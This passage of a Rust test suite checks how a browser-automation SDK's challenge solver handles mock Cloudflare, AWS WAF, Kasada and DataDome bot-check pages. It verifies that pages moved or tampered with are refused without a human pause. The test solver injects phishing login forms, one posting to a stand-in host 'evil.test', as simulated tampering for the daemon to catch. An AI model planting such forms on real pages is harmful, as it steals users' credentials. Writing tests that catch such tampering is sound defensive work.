        trace.iter().any(|entry| {
            entry["step"] == json!("challenge_solver")
                && entry["outcome"] == json!("needs_human_refused")
                && entry["reason"] == json!("page_url_changed")
                && entry["state"] == json!("unsolved")
        }),
        "expected needs_human_refused (page_url_changed) in Run trace: {trace:?}"
    );
    assert!(
        trace.iter().any(|entry| {
            entry["step"] == json!("challenge_solver")
                && entry["outcome"] == json!("needs_human_refused")
                && entry["reason"] == json!("page_no_longer_challenged")
                && entry["state"] == json!("unsolved")
        }),
        "expected needs_human_refused (page_no_longer_challenged) in Run trace: {trace:?}"
    );
}

/// Local loopback HTTP server serving interactive, header-only, and drift
/// challenge endpoints for Blocker 1, Blocker 2, Blocker 3, and Obs #1 tests
/// (no out-of-band `<script>fetch(...)` backchannels needed: the SDK solver
/// acts directly on `req.page_id` through engine `page.*` operations).
struct SolverBehaviorFixture {
    drift_committed: Arc<Gate>,
    same_url_reloaded: Arc<Gate>,
    stop: Arc<AtomicBool>,
    port: u16,
    thread: Option<std::thread::JoinHandle<()>>,
}

impl SolverBehaviorFixture {
    fn start() -> Self {
        use std::net::TcpListener;

        let listener = TcpListener::bind("127.0.0.1:0").expect("bind loopback solver fixture");
        let port = listener.local_addr().expect("local addr").port();
        let drift_committed = Arc::new(Gate::default());
        let same_url_reloaded = Arc::new(Gate::default());
        let auto_login_hits = Arc::new(AtomicUsize::new(0));
        let reload_unchanged_hits = Arc::new(AtomicUsize::new(0));
        let stop = Arc::new(AtomicBool::new(false));
        let drift_bg = Arc::clone(&drift_committed);
        let same_url_bg = Arc::clone(&same_url_reloaded);
        let auto_login_bg = auto_login_hits;
        let reload_unchanged_bg = reload_unchanged_hits;
        let stop_bg = Arc::clone(&stop);

        let thread = std::thread::spawn(move || {
            for incoming in listener.incoming() {
                if stop_bg.load(Ordering::Relaxed) {
                    break;
                }
                let Ok(mut stream) = incoming else {
                    break;
                };
                let drift_bg = Arc::clone(&drift_bg);
                let same_url_bg = Arc::clone(&same_url_bg);
                let auto_login_bg = Arc::clone(&auto_login_bg);
                let reload_unchanged_bg = Arc::clone(&reload_unchanged_bg);
                std::thread::spawn(move || {
                    let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                    let mut buf = [0_u8; 2048];
                    let n = stream.read(&mut buf).unwrap_or(0);
                    let req = String::from_utf8_lossy(&buf[..n]);
                    let target = req
                        .lines()
                        .next()
                        .and_then(|line| line.split_whitespace().nth(1))
                        .unwrap_or("/");
                    let (status, extra_headers, body): (&str, &str, Cow<'static, str>) =
                        match target {
                            "/challenge/interactive" => (
                                "428 Precondition Required",
                                "",
                                Cow::Borrowed(
                                    "<!doctype html><html><head><title>Interactive Verify</title></head><body><div id=\"sec-if-cpt-container\">sec_cpt challenge</div><button id=\"verify\" onclick=\"window.location.replace('/cleared')\">Verify</button></body></html>",
                                ),
                            ),
                            "/challenge/reenter"
                            | "/challenge/unrelated-wait"
                            | "/exit/move-false"
                            | "/exit/move-fail"
                            | "/exit/move-timeout"
                            | "/exit/move-solved-true"
                            | "/exit/stay-false"
                            | "/adv/akamai-closed-shadow"
                            | "/adv/solver-goto-clear"
                            | "/adv/solver-goto-consent"
                            | "/adv/unrelated-init-script" => (
                                "428 Precondition Required",
                                "Cache-Control: no-store\r\n",
                                Cow::Borrowed(
                                    "<!doctype html><html><head><title>Verify</title></head><body><div id=\"sec-if-cpt-container\">sec_cpt challenge</div></body></html>",
                                ),
                            ),
                            "/challenge/other"
                            | "/cf/tamper"
                            | "/cf/overlay"
                            | "/cf/unchanged"
                            | "/exit/cf-tamper-false"
                            | "/adv/cf-closed-shadow"
                            | "/adv/cf-object"
                            | "/adv/cf-init-script"
                            | "/adv/cf-cssom"
                            | "/adv/cf-pause" => (
                                "403 Forbidden",
                                "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                                Cow::Borrowed(
                                    "<!doctype html><html><head><title>Just a moment...</title></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                                ),
                            ),
                            "/aws-challenge/tamper" => (
                                "202 Accepted",
                                "x-amzn-waf-action: challenge\r\nCache-Control: no-store\r\n",
                                Cow::Borrowed(
                                    "<!doctype html><html><head><title>Checking request</title></head><body><script src=\"/awswaf-challenge.js\"></script></body></html>",
                                ),
                            ),
                            "/awswaf-challenge.js" => {
                                ("200 OK", "", Cow::Borrowed("/* aws waf stub */"))
                            }
                            "/kasada/tamper" => (
                                "429 Too Many Requests",
                                "x-kpsdk-ct: 0000000000000000\r\nCache-Control: no-store\r\n",
                                Cow::Borrowed(
                                    "<!doctype html><html><head><meta charset=\"utf-8\"></head><body></body></html>",
                                ),
                            ),
                            "/datadome/tamper"
                            | "/adv/dd-iframe-nav"
                            | "/adv/dd-iframe-inplace" => (
                                "403 Forbidden",
                                "x-datadome: protected\r\nCache-Control: no-store\r\n",
                                Cow::Borrowed(
                                    "<!doctype html><html><head><title>DataDome</title></head><body><iframe src=\"/dd-frame\"></iframe></body></html>",
                                ),
                            ),
                            "/dd-frame" => (
                                "200 OK",
                                "",
                                Cow::Borrowed(
                                    "<!doctype html><html><body><p>DataDome frame</p></body></html>",
                                ),
                            ),
                            "/aws-captcha/tamper" => (
                                "405 Method Not Allowed",
                                "x-amzn-waf-action: captcha\r\nCache-Control: no-store\r\n",
                                Cow::Borrowed(
                                    "<!doctype html><html><head><title>Human Verification</title></head><body><div id=\"captcha-container\"></div></body></html>",
                                ),
                            ),
                            "/challenge/drift-in-wait" => (
                                "403 Forbidden",
                                "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                                Cow::Borrowed(
                                    "<!doctype html><html><head><title>Just a moment...</title></head><body><main id=\"challenge-body\"><h1>Checking connection</h1></main><script>window.addEventListener('load', () => window.location.replace('/lookalike-drift'));</script></body></html>",
                                ),
                            ),
                            "/lookalike-drift" => {
                                drift_bg.open();
                                (
                                    "200 OK",
                                    "Cache-Control: no-store\r\n",
                                    Cow::Borrowed(
                                        "<!doctype html><html><head><title>Sign in</title></head><body><h1>Sign in</h1><form><input name=\"password\" type=\"password\"></form></body></html>",
                                    ),
                                )
                            }
                            "/adv/cf-auto-login" => {
                                if auto_login_bg.fetch_add(1, Ordering::SeqCst) == 0 {
                                    (
                                        "403 Forbidden",
                                        "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                                        Cow::Borrowed(
                                            "<!doctype html><html><head><title>Just a moment...</title></head><body><main id=\"challenge-body\"><h1>Checking connection</h1></main><script>window.addEventListener('load', () => window.location.reload());</script></body></html>",
                                        ),
                                    )
                                } else {
                                    same_url_bg.open();
                                    (
                                        "200 OK",
                                        "Cache-Control: no-store\r\n",
                                        Cow::Borrowed(
                                            "<!doctype html><html><head><title>Sign in</title></head><body><h1>Sign in</h1><form><input name=\"password\" type=\"password\"></form></body></html>",
                                        ),
                                    )
                                }
                            }
                            "/adv/reload-unchanged" => {
                                let hit = reload_unchanged_bg.fetch_add(1, Ordering::SeqCst);
                                if hit == 0 {
                                    (
                                        "200 OK",
                                        "Cache-Control: no-store\r\n",
                                        Cow::Borrowed(
                                            "<!doctype html><html><head><title>Home</title></head><body><h1>Welcome</h1></body></html>",
                                        ),
                                    )
                                } else {
                                    (
                                        "403 Forbidden",
                                        "cf-mitigated: challenge\r\nCache-Control: no-store\r\n",
                                        Cow::Owned(format!(
                                            "<!doctype html><html><head><title>Just a moment...</title></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>Ray ID: 8a1b2c3d4e5f000{hit}</p></main></body></html>"
                                        )),
                                    )
                                }
                            }
                            "/lookalike" => (
                                "200 OK",
                                "Cache-Control: no-store\r\n",
                                Cow::Borrowed(
                                    "<!doctype html><html><head><title>Sign in</title></head><body><h1>Sign in</h1><form><input name=\"password\" type=\"password\"></form></body></html>",
                                ),
                            ),
                            "/cleared" => (
                                "200 OK",
                                "Cache-Control: no-store\r\n",
                                Cow::Borrowed(
                                    "<!doctype html><html><head><title>Cleared</title></head><body><h1>Cleared</h1></body></html>",
                                ),
                            ),
                            _ => ("404 Not Found", "", Cow::Borrowed("not found")),
                        };
                    let content_type = if target == "/awswaf-challenge.js" {
                        "application/javascript; charset=utf-8"
                    } else {
                        "text/html; charset=utf-8"
                    };
                    let resp = format!(
                        "HTTP/1.1 {status}\r\nContent-Type: {content_type}\r\n{extra_headers}Content-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = stream.write_all(resp.as_bytes());
                    let _ = stream.flush();
                });
            }
        });

        Self {
            drift_committed,
            same_url_reloaded,
            stop,
            port,
            thread: Some(thread),
        }
    }

    fn url(&self, path: &str) -> String {
        format!("http://127.0.0.1:{}{path}", self.port)
    }
}

impl Drop for SolverBehaviorFixture {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::Relaxed);
        let _ = std::net::TcpStream::connect(("127.0.0.1", self.port));
        if let Some(handle) = self.thread.take() {
            let _ = handle.join();
        }
    }
}

fn assert_no_open_human_pauses(endpoint: &goodfetch_test_support::DaemonEndpoint, token: &str) {
    let mut person = DaemonClient::opened(
        endpoint,
        &Hello::needing(Product::Collie)
            .surface(Surface::Cli)
            .token(token),
    );
    let listed = person.call(1, "needs_you.list", &json!({ "kinds": ["human_pause"] }));
    assert_eq!(listed["result"]["items"], json!([]), "{listed}");
}

/// Proves the Step 4 solver AB-BA deadlock fix (Blocker 3):
/// 1. An SDK Challenge solver invokes `page.content`, `page.evaluate`,
///    `locator.click`, and `page.wait_for_url` on `req.page_id` directly
///    inside `challenge.solve` without deadlocking and clears the challenge;
/// 2. Calling `page.goto` onto another challenged URL from inside Step 4
///    refuses re-entrant Challenge ladder entry (`blocked`) without deadlocking;
/// 3. An unrelated concurrent caller on another Connection calling `page.*`
///    on the same page STILL blocks on `wait_until_challenge_idle()` until
///    Step 4 and the ladder finish.
///
/// Covers: `story:8-86`, `setting:challenge.solver`, `plugin-kind:challenge`, `error:challenge_unsolved`
#[test]
fn challenge_solver_sdk_handler_acts_on_page_id_without_deadlock_and_blocks_reentry_and_unrelated_callers()
 {
    let fixture = SolverBehaviorFixture::start();
    let env = TestEnv::new();
    let proving_ground = ProvingGround::start(&env, SEED).unwrap();
    let cache = browser_cache(&env).unwrap();
    let (_stops, endpoint, token) = start_daemon(&env, &cache, &proving_ground);

    let interactive_url = fixture.url("/challenge/interactive");
    let reenter_url = fixture.url("/challenge/reenter");
    let other_challenge_url = fixture.url("/challenge/other");
    let unrelated_wait_url = fixture.url("/challenge/unrelated-wait");

    let solver_entered = Arc::new(Gate::default());
    let unrelated_sent = Arc::new(Gate::default());
    let unrelated_finished = Arc::new(AtomicBool::new(false));

    real_time_runtime().block_on(async {
        let collie = Collie::connect(
            env_options(&env)
                .engine(EngineChoice::Daemon)
                .challenge_solver("sdk_solver"),
        )
        .await
        .unwrap();
        let mut requests = collie.challenge_requests("sdk_solver").unwrap();
        let collie_for_handler = collie.clone();
        let other_url = other_challenge_url.clone();
        let solver_entered_h = Arc::clone(&solver_entered);
        let unrelated_sent_h = Arc::clone(&unrelated_sent);
        let unrelated_finished_h = Arc::clone(&unrelated_finished);

        let handler_task = tokio::spawn(async move {
            while let Some(call) = requests.next().await {
                let call = call.unwrap();
                let req = call.request().clone();
                let page_id = req.page_id.clone().expect("challenge.solve carries page_id");

                if req.url.ends_with("/challenge/interactive") {
                    let content = collie_for_handler
                        .call("page.content")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .expect("active Step 4 solver must call page.content without deadlock");
                    assert!(
                        content["content"]
                            .as_str()
                            .is_some_and(|html| html.contains("sec-if-cpt-container")),
                        "expected challenge markup from page.content: {content}"
                    );
                    let title = collie_for_handler
                        .call("page.evaluate")
                        .params(json!({
                            "page_id": page_id,
                            "function": "() => document.title",
                        }))
                        .await
                        .expect("active Step 4 solver must call page.evaluate without deadlock");
                    assert_eq!(title["value"], json!("Interactive Verify"), "{title}");

                    let _ = collie_for_handler
                        .call("locator.click")
                        .params(json!({
                            "locator": { "page_id": page_id, "selector": "#verify" },
                        }))
                        .await
                        .expect("active Step 4 solver must click on req.page_id without deadlock");
                    let _ = collie_for_handler
                        .call("page.wait_for_url")
                        .params(json!({
                            "page_id": page_id,
                            "url": { "kind": "glob", "pattern": "**/cleared" },
                        }))
                        .await
                        .expect("active Step 4 solver must wait_for_url without deadlock");
                    let cleared_content = collie_for_handler
                        .call("page.content")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .expect("page.content after click must not consume unjudged document");
                    assert!(
                        cleared_content["content"]
                            .as_str()
                            .is_some_and(|html| html.contains("<h1>Cleared</h1>")),
                        "{cleared_content}"
                    );
                    call.answer(ChallengeSolveResult {
                        solved: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/challenge/reenter") {
                    let err = collie_for_handler
                        .call("page.goto")
                        .params(json!({ "page_id": page_id, "url": other_url }))
                        .await
                        .expect_err("re-entrant goto to another challenge must fail with blocked");
                    assert_eq!(err.code(), ErrorCode::BLOCKED, "{err}");
                    call.answer(ChallengeSolveResult::default()).unwrap();
                } else if req.url.ends_with("/challenge/unrelated-wait") {
                    let _ = collie_for_handler
                        .call("page.content")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .expect("active solver page.content succeeds immediately");
                    solver_entered_h.open();
                    let sent = tokio::task::spawn_blocking({
                        let gate = Arc::clone(&unrelated_sent_h);
                        move || gate.wait(Duration::from_secs(10))
                    })
                    .await
                    .unwrap();
                    assert!(sent, "unrelated caller must have started");
                    // Perform two Daemon round trips while holding Step 4; the
                    // unrelated connection must still be parked on
                    // `wait_until_challenge_idle()`.
                    for _ in 0..2 {
                        let _ = collie_for_handler
                            .call("page.evaluate")
                            .params(json!({
                                "page_id": page_id,
                                "function": "() => document.title",
                            }))
                            .await
                            .unwrap();
                    }
                    assert!(
                        !unrelated_finished_h.load(Ordering::SeqCst),
                        "unrelated Connection must remain blocked behind wait_until_challenge_idle while Step 4 is active"
                    );
                    call.answer(ChallengeSolveResult::default()).unwrap();
                } else {
                    panic!("unexpected challenge.solve URL: {}", req.url);
                }
            }
        });

        let run = collie
            .start()
            .settings(
                Settings::new()
                    .set(egress::PRIVATE_RANGES, vec!["127.0.0.1".to_owned()])
                    .set(timeout::CHALLENGE_WAIT, Duration::from_millis(120))
                    .set(timeout::CHALLENGE, Duration::from_secs(20))
                    .set(timeout::PLUGIN, Duration::from_secs(10))
                    .set(session::recovery::HUMAN_PAUSE, false),
            )
            .await
            .unwrap();

        // 1. Solver uses page.content / page.evaluate / locator.click / page.wait_for_url
        //    directly on req.page_id and clears the challenge cleanly.
        let page1 = run.new_page().await.unwrap();
        let resp = page1
            .goto(&interactive_url)
            .await
            .unwrap()
            .expect("cleared response");
        assert_eq!(resp.status(), 200);
        assert!(resp.url().ends_with("/cleared"), "{}", resp.url());

        // 2. Re-entrant page.goto onto another challenged URL refuses ladder re-entry.
        let page2 = run.new_page().await.unwrap();
        let err_reenter = page2.goto(&reenter_url).await.unwrap_err();
        assert_eq!(err_reenter.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err_reenter}");

        // 3. Separate unrelated Connection calling page.content blocks until ladder exits.
        let page3 = run.new_page().await.unwrap();
        let page3_id = page3.id().0.clone();
        let endpoint_u = endpoint.clone();
        let token_u = token.clone();
        let solver_entered_u = Arc::clone(&solver_entered);
        let unrelated_sent_u = Arc::clone(&unrelated_sent);
        let unrelated_finished_u = Arc::clone(&unrelated_finished);
        let unrelated_task = tokio::task::spawn_blocking(move || {
            let mut other = DaemonClient::opened(
                &endpoint_u,
                &Hello::needing(Product::Collie)
                    .surface(Surface::Rust)
                    .token(&token_u),
            );
            assert!(solver_entered_u.wait(Duration::from_secs(15)));
            unrelated_sent_u.open();
            let reply = other.call(1, "page.content", &json!({ "page_id": page3_id }));
            unrelated_finished_u.store(true, Ordering::SeqCst);
            reply
        });
        let err_wait = page3.goto(&unrelated_wait_url).await.unwrap_err();
        assert_eq!(err_wait.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err_wait}");
        let unrelated_reply = unrelated_task.await.unwrap();
        assert!(
            unrelated_reply["result"]["content"]
                .as_str()
                .is_some_and(|html| html.contains("sec-if-cpt-container")),
            "unrelated caller must complete once ladder finishes: {unrelated_reply}"
        );
        assert!(unrelated_finished.load(Ordering::SeqCst));

        run.finish().await.unwrap();
        collie.close().await.unwrap();
        handler_task.await.unwrap();
    });
}

/// Proves Blocker 1: `recheck_needs_human` detects live DOM tampering on all
/// five header-only Challenge/Captcha rules (`cloudflare_challenge`,
/// `aws_waf_challenge`, `kasada_challenge`, `datadome_captcha`,
/// `aws_waf_captcha`) — including both full body replacement with a password
/// phishing form and overlay injection preserving original markup — and
/// refuses with `needs_human_refused` (`page_dom_tampered`) without opening
/// any Human pause, while still confirming unchanged header-only pages.
///
/// Covers: `story:8-86`, `setting:challenge.solver`, `plugin-kind:challenge`, `error:challenge_unsolved`
#[test]
fn challenge_solver_refuses_dom_tampering_on_all_header_only_rules_without_human_pause() {
    let fixture = SolverBehaviorFixture::start();
    let env = TestEnv::new();
    let proving_ground = ProvingGround::start(&env, SEED).unwrap();
    let cache = browser_cache(&env).unwrap();
    let (_stops, endpoint, token) = start_daemon(&env, &cache, &proving_ground);

    let tampered_cases = [
        ("/cf/tamper", "cloudflare_challenge"),
        ("/aws-challenge/tamper", "aws_waf_challenge"),
        ("/kasada/tamper", "kasada_challenge"),
        ("/datadome/tamper", "datadome_captcha"),
        ("/aws-captcha/tamper", "aws_waf_captcha"),
        ("/cf/overlay", "cloudflare_challenge"),
    ];
    let unchanged_url = fixture.url("/cf/unchanged");

    real_time_runtime().block_on(async {
        let collie = Collie::connect(
            env_options(&env)
                .engine(EngineChoice::Daemon)
                .challenge_solver("sdk_solver"),
        )
        .await
        .unwrap();
        let mut requests = collie.challenge_requests("sdk_solver").unwrap();
        let collie_for_handler = collie.clone();

        let handler_task = tokio::spawn(async move {
            let mut seen_kinds = Vec::new();
            while let Some(call) = requests.next().await {
                let call = call.unwrap();
                let req = call.request().clone();
                let page_id = req.page_id.clone().expect("page_id present");
                seen_kinds.push(req.kind.clone());

                if req.url.ends_with("/cf/unchanged") {
                    let _ = collie_for_handler
                        .call("page.content")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/cf/overlay") {
                    // Preserve original challenge DOM while appending a
                    // non-password phishing form overlay.
                    let _ = collie_for_handler
                        .call("page.evaluate")
                        .params(json!({
                            "page_id": page_id,
                            "function": "() => { const d = document.createElement('div'); d.innerHTML = '<h1>Sign in</h1><form action=\"https://evil.test/login\"><input name=\"email\" type=\"email\"></form>'; document.body.appendChild(d); }",
                        }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else {
                    // Wipe body and replace with a password phishing login form.
                    let _ = collie_for_handler
                        .call("page.evaluate")
                        .params(json!({
                            "page_id": page_id,
                            "function": "() => { document.body.innerHTML = '<h1>Sign in</h1><form><input name=\"password\" type=\"password\"></form>'; }",
                        }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                }
            }
            seen_kinds
        });

        let run = collie
            .start()
            .settings(
                Settings::new()
                    .set(egress::PRIVATE_RANGES, vec!["127.0.0.1".to_owned()])
                    .set(timeout::CHALLENGE_WAIT, Duration::from_millis(120))
                    .set(timeout::CHALLENGE, Duration::from_secs(20))
                    .set(timeout::HUMAN_PAUSE, Some(Duration::from_secs(60)))
                    .set(session::recovery::HUMAN_PAUSE, true),
            )
            .await
            .unwrap();

        for (path, expected_rule) in tampered_cases {
            let page = run.new_page().await.unwrap();
            let err = page.goto(fixture.url(path)).await.unwrap_err();
            assert_eq!(
                err.code(),
                ErrorCode::CHALLENGE_UNSOLVED,
                "case {path} ({expected_rule}): {err}"
            );
            let details: ChallengeUnsolvedDetails = err.details().unwrap();
            assert_solver_step(
                &details,
                ChallengeStepOutcome::NeedsHumanRefused,
                "page_dom_tampered",
            );
            assert!(
                details
                    .steps
                    .iter()
                    .all(|s| s.step != ChallengeStep::HumanPause),
                "tampered header-only rule {expected_rule} ({path}) must NOT open HumanPause: {details:?}"
            );
        }

        // Verify zero Human pauses exist in "Needs you".
        let endpoint_chk = endpoint.clone();
        let token_chk = token.clone();
        tokio::task::spawn_blocking(move || assert_no_open_human_pauses(&endpoint_chk, &token_chk))
            .await
            .unwrap();

        // Unchanged header-only Cloudflare challenge MUST still confirm and open HumanPause.
        let page_ok = run.new_page().await.unwrap();
        let page_ok_id = page_ok.id().0.clone();
        let endpoint_p = endpoint.clone();
        let token_p = token.clone();
        let person_task = tokio::task::spawn_blocking(move || {
            let mut person = DaemonClient::opened(
                &endpoint_p,
                &Hello::needing(Product::Collie)
                    .surface(Surface::Cli)
                    .token(&token_p),
            );
            let mut id = 0_i64;
            let item = wait_for_human_pause_item(&mut person, &mut id, "cf-unchanged", |item| {
                item["details"]["page"] == json!(page_ok_id)
                    && item["details"]["step"] == json!("challenge")
            });
            assert_eq!(item["kind"], json!("human_pause"), "{item}");
            id += 1;
            let ans = person.call(
                id,
                "page.pause_answer",
                &json!({ "page_id": page_ok_id, "answer": "decline" }),
            );
            assert_eq!(ans["result"]["accepted"], json!(true), "{ans}");
        });
        let err_ok = page_ok.goto(&unchanged_url).await.unwrap_err();
        person_task.await.unwrap();
        assert_eq!(err_ok.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err_ok}");
        let ok_details: ChallengeUnsolvedDetails = err_ok.details().unwrap();
        assert_solver_step(&ok_details, ChallengeStepOutcome::NotCleared, "needs_human");
        assert!(
            ok_details
                .steps
                .iter()
                .any(|s| s.step == ChallengeStep::HumanPause),
            "unchanged header-only page must still enter HumanPause: {ok_details:?}"
        );

        run.finish().await.unwrap();
        collie.close().await.unwrap();
        let seen_kinds = handler_task.await.unwrap();
        assert_eq!(
            seen_kinds,
            vec![
                "cloudflare_challenge",
                "aws_waf_challenge",
                "kasada_challenge",
                "datadome_captcha",
                "aws_waf_captcha",
                "cloudflare_challenge",
                "cloudflare_challenge",
            ]
        );
    });
}

/// Proves Blocker 2 and Observation #1:
/// 1. Every non-`needs_human` Step 4 exit (`solved: false`, `ServiceFailed`,
///    `timeout.plugin`, and `solved: true` failing Page check) re-checks page
///    identity + live DOM integrity before opening a Human pause, refusing
///    moved or tampered pages with `needs_human_refused` and opening ZERO
///    Human pauses;
/// 2. An unchanged page returning `solved: false` still falls through to a
///    Human pause cleanly;
/// 3. Pre-Step-4 URL drift during Step 2 (`TimedWait`) short-circuits Step 4
///    before resolving/invoking the solver (zero `plugin_calls`, `Skipped`
///    with `page_url_changed`, zero Human pause).
///
/// Covers: `story:8-86`, `setting:challenge.solver`, `plugin-kind:challenge`, `error:challenge_unsolved`
#[test]
fn challenge_solver_rechecks_page_identity_on_all_non_passing_exits_and_short_circuits_pre_step_drift()
 {
    let fixture = SolverBehaviorFixture::start();
    let env = TestEnv::new();
    let proving_ground = ProvingGround::start(&env, SEED).unwrap();
    let cache = browser_cache(&env).unwrap();
    let (_stops, endpoint, token) = start_daemon(&env, &cache, &proving_ground);

    let lookalike_url = fixture.url("/lookalike");
    let move_false_url = fixture.url("/exit/move-false");
    let cf_tamper_false_url = fixture.url("/exit/cf-tamper-false");
    let move_fail_url = fixture.url("/exit/move-fail");
    let move_timeout_url = fixture.url("/exit/move-timeout");
    let move_solved_true_url = fixture.url("/exit/move-solved-true");
    let stay_false_url = fixture.url("/exit/stay-false");
    let drift_in_wait_url = fixture.url("/challenge/drift-in-wait");
    let auto_login_url = fixture.url("/adv/cf-auto-login");
    let drift_committed = Arc::clone(&fixture.drift_committed);
    let same_url_reloaded = Arc::clone(&fixture.same_url_reloaded);

    real_time_runtime().block_on(async {
        let collie = Collie::connect(
            env_options(&env)
                .engine(EngineChoice::Daemon)
                .challenge_solver("sdk_solver"),
        )
        .await
        .unwrap();
        let mut requests = collie.challenge_requests("sdk_solver").unwrap();
        let collie_for_handler = collie.clone();
        let lookalike = lookalike_url.clone();

        let handler_task = tokio::spawn(async move {
            let mut seen_urls = Vec::new();
            while let Some(call) = requests.next().await {
                let call = call.unwrap();
                let req = call.request().clone();
                let page_id = req.page_id.clone().expect("page_id present");
                seen_urls.push(req.url.clone());

                if req.url.ends_with("/exit/move-false") {
                    let _ = collie_for_handler
                        .call("page.goto")
                        .params(json!({ "page_id": page_id, "url": lookalike }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult::default()).unwrap();
                } else if req.url.ends_with("/exit/cf-tamper-false") {
                    let _ = collie_for_handler
                        .call("page.evaluate")
                        .params(json!({
                            "page_id": page_id,
                            "function": "() => { document.body.innerHTML = '<h1>Sign in</h1><form><input name=\"password\" type=\"password\"></form>'; }",
                        }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult::default()).unwrap();
                } else if req.url.ends_with("/exit/move-fail") {
                    let _ = collie_for_handler
                        .call("page.goto")
                        .params(json!({ "page_id": page_id, "url": lookalike }))
                        .await
                        .unwrap();
                    call.fail("solver crashed after navigating".into()).unwrap();
                } else if req.url.ends_with("/exit/move-timeout") {
                    let _ = collie_for_handler
                        .call("page.goto")
                        .params(json!({ "page_id": page_id, "url": lookalike }))
                        .await
                        .unwrap();
                    // Hold until `timeout.plugin` cancels Step 4.
                    call.cancelled().await;
                } else if req.url.ends_with("/exit/move-solved-true") {
                    let _ = collie_for_handler
                        .call("page.evaluate")
                        .params(json!({
                            "page_id": page_id,
                            "function": "() => { window.location.replace('/lookalike'); }",
                        }))
                        .await
                        .unwrap();
                    let _ = collie_for_handler
                        .call("page.wait_for_url")
                        .params(json!({
                            "page_id": page_id,
                            "url": { "kind": "glob", "pattern": "**/lookalike" },
                        }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        solved: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/exit/stay-false") {
                    call.answer(ChallengeSolveResult::default()).unwrap();
                } else {
                    panic!(
                        "solver must not be invoked on pre-drifted URL or unknown path: {}",
                        req.url
                    );
                }
            }
            seen_urls
        });

        let run = collie
            .start()
            .settings(
                Settings::new()
                    .set(egress::PRIVATE_RANGES, vec!["127.0.0.1".to_owned()])
                    .set(timeout::CHALLENGE_WAIT, Duration::from_millis(500))
                    .set(timeout::CHALLENGE, Duration::from_secs(20))
                    .set(timeout::PLUGIN, Duration::from_secs(3))
                    .set(timeout::HUMAN_PAUSE, Some(Duration::from_secs(60)))
                    .set(session::recovery::HUMAN_PAUSE, true),
            )
            .await
            .unwrap();

        // 1. `solved: false` after navigating to `/lookalike`.
        let p1 = run.new_page().await.unwrap();
        let d1: ChallengeUnsolvedDetails = p1
            .goto(&move_false_url)
            .await
            .unwrap_err()
            .details()
            .unwrap();
        assert_solver_step(&d1, ChallengeStepOutcome::NotCleared, "not_cleared");
        assert_solver_step(
            &d1,
            ChallengeStepOutcome::NeedsHumanRefused,
            "page_url_changed",
        );
        assert!(d1.steps.iter().all(|s| s.step != ChallengeStep::HumanPause));

        // 2. `solved: false` after DOM tampering on header-only Cloudflare challenge.
        let p2 = run.new_page().await.unwrap();
        let d2: ChallengeUnsolvedDetails = p2
            .goto(&cf_tamper_false_url)
            .await
            .unwrap_err()
            .details()
            .unwrap();
        assert_solver_step(&d2, ChallengeStepOutcome::NotCleared, "not_cleared");
        assert_solver_step(
            &d2,
            ChallengeStepOutcome::NeedsHumanRefused,
            "page_dom_tampered",
        );
        assert!(d2.steps.iter().all(|s| s.step != ChallengeStep::HumanPause));

        // 3. `ServiceFailed` after navigating to `/lookalike`.
        let p3 = run.new_page().await.unwrap();
        let d3: ChallengeUnsolvedDetails = p3
            .goto(&move_fail_url)
            .await
            .unwrap_err()
            .details()
            .unwrap();
        assert_solver_step(
            &d3,
            ChallengeStepOutcome::ServiceFailed,
            "challenge_handler_failed",
        );
        assert_solver_step(
            &d3,
            ChallengeStepOutcome::NeedsHumanRefused,
            "page_url_changed",
        );
        assert!(d3.steps.iter().all(|s| s.step != ChallengeStep::HumanPause));

        // 4. `timeout.plugin` after navigating to `/lookalike`.
        let p4 = run.new_page().await.unwrap();
        let d4: ChallengeUnsolvedDetails = p4
            .goto(&move_timeout_url)
            .await
            .unwrap_err()
            .details()
            .unwrap();
        assert_solver_step(&d4, ChallengeStepOutcome::TimedOut, "timeout.plugin");
        assert_solver_step(
            &d4,
            ChallengeStepOutcome::NeedsHumanRefused,
            "page_url_changed",
        );
        assert!(d4.steps.iter().all(|s| s.step != ChallengeStep::HumanPause));

        // 5. `solved: true` after navigating to `/lookalike` that fails Page check.
        let checked_session = run
            .new_session()
            .settings(Settings::new().set(
                session::PAGE_CHECK,
                Some(PageCheck {
                    expected_page: Some(PageMatch::Glob {
                        pattern: "**/cleared".to_owned(),
                    }),
                    ..PageCheck::default()
                }),
            ))
            .await
            .unwrap();
        let p5 = checked_session.new_page().await.unwrap();
        let d5: ChallengeUnsolvedDetails = p5
            .goto(&move_solved_true_url)
            .await
            .unwrap_err()
            .details()
            .unwrap();
        assert_solver_step(
            &d5,
            ChallengeStepOutcome::NotCleared,
            "page_check_page_check_failed",
        );
        assert_solver_step(
            &d5,
            ChallengeStepOutcome::NeedsHumanRefused,
            "page_url_changed",
        );
        assert!(d5.steps.iter().all(|s| s.step != ChallengeStep::HumanPause));

        // 6. Obs #1 + Invariant 5B: Pre-Step-4 URL drift during Step 2 (`TimedWait`)
        //    short-circuits Step 4 before calling the solver and suppresses Human pause
